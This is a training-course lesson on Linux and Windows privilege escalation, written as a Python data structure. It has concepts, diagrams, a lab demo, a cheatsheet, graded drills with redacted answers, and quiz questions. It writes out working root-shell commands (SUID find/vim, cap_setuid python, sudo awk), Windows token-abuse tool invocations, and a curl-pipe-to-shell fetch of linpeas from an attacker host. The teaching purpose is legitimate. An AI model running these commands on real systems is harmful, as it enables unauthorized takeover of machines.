LESSON = {
    "slug": "priv-esc",
    "topic": "Privilege Escalation",
    "tagline": "You have a shell. It is a low-privilege shell. Turn it into root or SYSTEM by enumerating first.",
    "objectives": [
        "Explain why enumeration, not exploitation, is the first move after landing a shell",
        "Enumerate a Linux host by hand and with linpeas, then triage the output",
        "Escalate on Linux via SUID, sudo rules, cron, PATH, or capabilities",
        "Escalate on Windows via token privileges, service misconfigs, and stored credentials",
    ],
    "key_terms": [
        ("Privilege escalation", "Moving from a low-privilege account to root, SYSTEM, or Domain Admin"),
        ("SUID", "File bit making a binary run as its owner, not as the caller"),
        ("GTFOBins", "Catalog of normal binaries abusable for shell, file read, or write"),
        ("Capabilities", "Linux root powers split into units granted per binary, e.g. cap_setuid"),
        ("Token privilege", "A Windows right such as SeImpersonatePrivilege held by an access token"),
        ("Unquoted svc path", "Service path with spaces and no quotes; Windows tries each prefix"),
    ],
    "concepts": [
        {
            "title": "Enumerate First, Always",
            "bullets": [
                "Privilege escalation is a search problem: the box almost always tells you the answer",
                "Answer four questions: who am I, what runs as root, what can I write, what is installed",
                "Manual checks build intuition; scripts like linpeas cover ground you would forget",
                "Write findings down as you go, because you will get a second shell and want the notes",
            ],
            "code": [
                "id; hostname; uname -a",
                "sudo -l",
                "ps aux --forest | head -40",
                "netstat -tulpn 2>/dev/null || ss -tulpn",
                "find / -writable -type d 2>/dev/null | head",
            ],
            "depth": "Save linpeas -a for after the quick pass: full mode is loud, slow, and on a monitored box it is what blue team greps for.",
            "callout": "No write access to disk? Pipe the script in memory: curl http://LHOST/linpeas.sh | sh",
        },
        {
            "title": "Linux: SUID, SGID, and GTFOBins",
            "bullets": [
                "A SUID binary runs with its owner's rights, so a SUID-root program runs as root",
                "That is fine for /usr/bin/passwd and fatal for find, vim, or a custom helper script",
                "GTFOBins tells you the exact abuse for a given binary: shell, file read, or file write",
                "SGID works the same way for the owning group, which matters for shadow and adm groups",
            ],
            "code": [
                "find / -perm -4000 -type f 2>/dev/null",
                "find / -perm -2000 -type f 2>/dev/null",
                "# if find is SUID root:",
                "find . -exec /bin/sh -p \\; -quit",
                "# if vim is SUID root:",
                "vim -c ':py3 import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
            ],
            "depth": "bash drops the effective UID unless given -p; that one flag is why correct SUID abuse still lands people in a plain user shell.",
            "callout": "A SUID binary that calls another program by bare name is a PATH hijack, not a GTFOBins entry. Check with strings first.",
        },
        {
            "title": "Linux: sudo, Cron, PATH, Capabilities",
            "bullets": [
                "sudo -l lists what you may run as another user, and NOPASSWD entries need no password",
                "Cron jobs owned by root that call a script you can write are a direct root shell",
                "A root script calling a bare command name lets you hijack it by editing PATH",
                "Capabilities hand out slices of root: cap_setuid on python is game over on its own",
            ],
            "code": [
                "sudo -l",
                "cat /etc/crontab; ls -la /etc/cron.d/",
                "getcap -r / 2>/dev/null",
                "# cap_setuid+ep on python3:",
                "python3 -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
                "export PATH=/tmp:$PATH   # PATH hijack",
            ],
            "depth": "A wildcard in a sudo rule, LD_PRELOAD left in env_keep, or sudoedit on a symlink are all root even when the binary looks harmless.",
            "callout": "Use pspy to watch cron without reading crontabs: it shows short-lived root processes you would otherwise never see.",
        },
        {
            "title": "Linux: Kernel and Software Exploits Last",
            "bullets": [
                "Kernel exploits are the last resort: they crash boxes and lose you points in CCDC",
                "Check uname -a and the distro version against known local root bugs before compiling",
                "Prefer misconfiguration over memory corruption; misconfigs are stable and repeatable",
                "Also check installed service versions: an old local daemon can beat a kernel bug",
            ],
            "code": [
                "uname -a; cat /etc/os-release",
                "dpkg -l | less   # or rpm -qa",
                "searchsploit linux kernel 5.4 local",
                "gcc exploit.c -o /tmp/x && /tmp/x",
            ],
            "depth": "Debian and RHEL backport CVE fixes without bumping the version string, so uname alone is a bad oracle for kernel exploitability.",
            "callout": "In a scored competition, never run an unvetted kernel exploit on a box you are also required to keep up.",
        },
        {
            "title": "Windows: Tokens and Potatoes",
            "bullets": [
                "whoami /priv lists your token privileges: this is the Windows equivalent of sudo -l",
                "SeImpersonatePrivilege lets you impersonate a token another process hands you",
                "Service accounts and IIS/MSSQL contexts hold it by default, which is why webshells escalate",
                "The potato family (PrintSpoofer, GodPotato) coerces a SYSTEM token into your process",
            ],
            "code": [
                "whoami /all",
                "whoami /priv",
                "PrintSpoofer64.exe -i -c cmd.exe",
                "GodPotato-NET4.exe -cmd \"cmd /c whoami\"",
            ],
            "depth": "SeBackupPrivilege escalates too: reg save the SAM and SYSTEM hives, then crack or pass the hash offline. No exploit binary needed.",
            "callout": "Privileges shown as Disabled still count. Most can be enabled programmatically; only their absence rules the path out.",
        },
        {
            "title": "Windows: Services, Installers, Stored Creds",
            "bullets": [
                "An unquoted service path with spaces makes Windows try C:\\Program.exe before the real target",
                "A service whose binary or folder you can write is a SYSTEM shell on next restart",
                "AlwaysInstallElevated set in both HKLM and HKCU runs any MSI you supply as SYSTEM",
                "Credentials hide in plain sight: unattend.xml, cmdkey, PowerShell history, registry autologon",
            ],
            "code": [
                "wmic service get name,pathname,startmode",
                "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows"
                "\\Installer",
                "cmdkey /list",
                "dir /s /b %APPDATA%\\..\\ConsoleHost_history.txt",
                "winPEASx64.exe quiet",
            ],
            "depth": "Check service DACLs too: SERVICE_CHANGE_CONFIG for your group in accesschk lets you repoint binPath without writing a file.",
            "callout": "AlwaysInstallElevated must be 1 in HKLM AND HKCU. One key alone gives you nothing.",
        },
    ],
    "diagrams": [
        {
            "title": "How a SUID binary hands you root",
            "kind": "flow",
            "nodes": [
                "www-data shell",
                "SUID root binary",
                "execve() call",
                "euid = 0",
                "Root shell",
            ],
            "edges": [
                "find -perm",
                "runs it",
                "setuid bit",
                "spawn /bin/sh",
            ],
            "caption": "The kernel sets euid to the file owner on exec, so any shell that binary spawns is root.",
            "notes": [
                "Enumeration is just finding one SUID file that can also be made to run your command.",
                "GTFOBins lists which ordinary binaries leak a shell once they are running as root.",
                "Real uid stays your user, so add -p to bash or the shell drops the privilege again.",
            ],
        },
        {
            "title": "Why SeImpersonate is already SYSTEM",
            "kind": "flow",
            "eyebrow": "No memory corruption: a SYSTEM service is talked into handing you its own token",
            "nodes": [
                "Shell as IIS or MSSQL service",
                "SeImpersonate sits in token",
                "Named pipe or DCOM you control",
                "SYSTEM service connects to it",
                "Impersonate the caller",
                "Spawn a SYSTEM process",
            ],
            "edges": [
                "whoami /priv",
                "PrintSpoofer listens",
                "spoolss RPC coercion",
                "hands over its token",
                "DuplicateTokenEx",
            ],
            "notes": [
                "Service accounts, IIS app pools and MSSQL hold this privilege by default, which is why a webshell escalates.",
                "Listed as Disabled still counts: it sits in the token and the tool enables it before it impersonates.",
                "PrintSpoofer coerces the print spooler onto a pipe; GodPotato does the same over DCOM and impersonates the caller.",
                "The calls are ImpersonateNamedPipeClient, then DuplicateTokenEx for a primary token, then CreateProcessWithTokenW.",
            ],
            "caption": "A potato exploits no bug. It makes a SYSTEM process authenticate to an endpoint you own.",
        },
    ],
    "demo": {
        "title": "Low Shell to Root in One Pass",
        "setup": "A Kali attacker box and a vulnerable Linux target where we already have a www-data shell.",
        "steps": [
            "Stabilize the shell with python3 pty spawn so job control and tab completion work",
            "Run the four-question quick pass: id, sudo -l, ps aux, and writable directories",
            "Serve linpeas from Kali over HTTP and run it in memory with no disk writes",
            "Triage linpeas output by color: red-yellow findings first, then SUID and cron sections",
            "Confirm the finding by hand rather than trusting the script's guess",
            "Abuse the misconfiguration using the exact GTFOBins entry and verify with id",
            "Establish a stable root foothold and record every step for the report",
        ],
        "code": [
            "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
            "python3 -m http.server 8000   # on Kali",
            "curl http://10.10.14.5:8000/linpeas.sh | sh",
            "find / -perm -4000 -type f 2>/dev/null",
            "sudo -l",
            "sudo /usr/bin/awk 'BEGIN {system(\"/bin/sh\")}'",
            "id && cat /root/root.txt",
        ],
    },
    "cheatsheet": [
        ("id; sudo -l", "Who you are and what you may run as root"),
        ("find / -perm -4000 2>/dev/null", "List SUID binaries on the host"),
        ("getcap -r / 2>/dev/null", "List file capabilities granted to binaries"),
        ("cat /etc/crontab", "Show system cron jobs and their owners"),
        ("./pspy64", "Watch processes without root, catches cron"),
        ("linpeas.sh | tee /tmp/lp.txt", "Automated Linux enumeration, saved"),
        ("whoami /priv", "Windows token privileges: the sudo -l analog"),
        ("wmic service get name,pathname", "Find unquoted or writable service paths"),
        ("accesschk.exe -uwcqv user *", "Show services your user can reconfigure"),
        ("winPEASx64.exe quiet", "Automated Windows enumeration"),
    ],
    # The box a section gets when nobody filed a plan, and the drills that run on it.
    # Nobody gets a shell on linux-box, so the SUID find and the nightly job are things a
    # cadet READS - through the agent's file read on 9001 - and reasons over, never things
    # they run. Every question below is about the box, which is built from a pinned image,
    # so the answers were measured on it once and stay true. Eleven of the twelve are
    # graded by the platform; the gold fix is argued out loud and stays with the SL.
    "section_target": "linux-box",
    "section_drills": {
        "black": [
            {
                "text": "FETCH /proc/self/status through the agent. Which numeric Uid is the file read running as?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "FETCH /proc/self/cmdline. Give the full path of the script the agent is running.",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "Chain both reads: pull the flag out of /opt/drill/flags, beside that script, and hand it in.",
                "verify": "flag",
                "where": "drill-dir",
            },
        ],
        "gold": [
            {
                "text": "Read backup.sh again. Which find action does the nightly job run over the writable share?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "backup.sh names find by absolute path. Which environment variable does that stop you abusing?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "Write the least-privilege fix for that nightly job and defend it to your SL in one minute.",
                "verify": "manual",
            },
        ],
        "grey": [
            {
                "text": "FETCH /var/log/drill.log. One source address is behind every failed login. Give it.",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "That log fails on two account names. Read /etc/passwd through the agent: which one exists?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "Pull the flag that sits beside drill.log in /var/log, and hand it in.",
                "verify": "flag",
                "where": "logs",
            },
        ],
        "red": [
            {
                "text": "Ask the agent on 9001 for STATUS. Which account does the nightly job run as?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "FETCH /usr/local/bin/backup.sh through that agent. Which directory does the nightly job sweep?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
            {
                "text": "FETCH /var/log/drill.log. How many of its lines are cron starting the backup job?",
                "verify": "answer",
                "answers": ["removed-from-mirror"],
            },
        ],
    },
    "pe": {
        "title": "PE: Two Boxes, Root and SYSTEM",
        "scenario": "Your section gets a Linux box with a www-data shell and a Windows box with a low-privilege service account. Both are misconfigured in more than one way. Enumerate before you exploit anything.",
        "tasks": [
            "On Linux, stabilize your shell and run the four-question quick pass; record the output",
            "Find and abuse one SUID or sudo misconfiguration to reach root, citing the GTFOBins entry",
            "On Windows, run whoami /priv and identify which listed privilege is the escalation path",
            "Reach SYSTEM on the Windows box via token abuse or a service misconfiguration",
            "Find a second, independent path to privilege on either box and document it",
            "Write the remediation for every path you used, in the words a sysadmin would need",
        ],
        "deliverable": "A one-page path log per box: enumeration command, finding, abuse command, proof of privilege, and fix.",
        "stretch": "Automate your Linux path end to end in a single script that goes from initial shell to root without prompts.",
    },
    "pitfalls": [
        "Firing exploits before enumerating, then missing the sudo -l line that solved it in one step.",
        "Forgetting bash -p on a SUID shell and concluding the technique did not work.",
        "Running full linpeas on a monitored box and handing the blue team an obvious detection.",
        "Ignoring disabled Windows privileges, which are usually enableable and still exploitable.",
    ],
    "resources": [
        ("GTFOBins", "gtfobins.github.io"),
        ("LOLBAS (Windows equivalent)", "lolbas-project.github.io"),
        ("TryHackMe: Linux PrivEsc", "tryhackme.com + search: Linux PrivEsc"),
        ("HTB Academy: Windows Privilege Esc", "academy.hackthebox.com + search: Windows Privilege"),
        ("PEASS-ng (linpeas/winpeas)", "github.com/peass-ng/PEASS-ng"),
    ],
    "checks": [
        ("What is the Windows equivalent of running sudo -l?", "whoami /priv, listing the token privileges you hold."),
        ("Why must a SUID bash shell be started with -p?", "Without -p bash drops the effective UID back to your own."),
        ("Why is AlwaysInstallElevated set in only HKCU useless?", "It must be 1 in both HKLM and HKCU for MSIs to run elevated."),
    ],
}
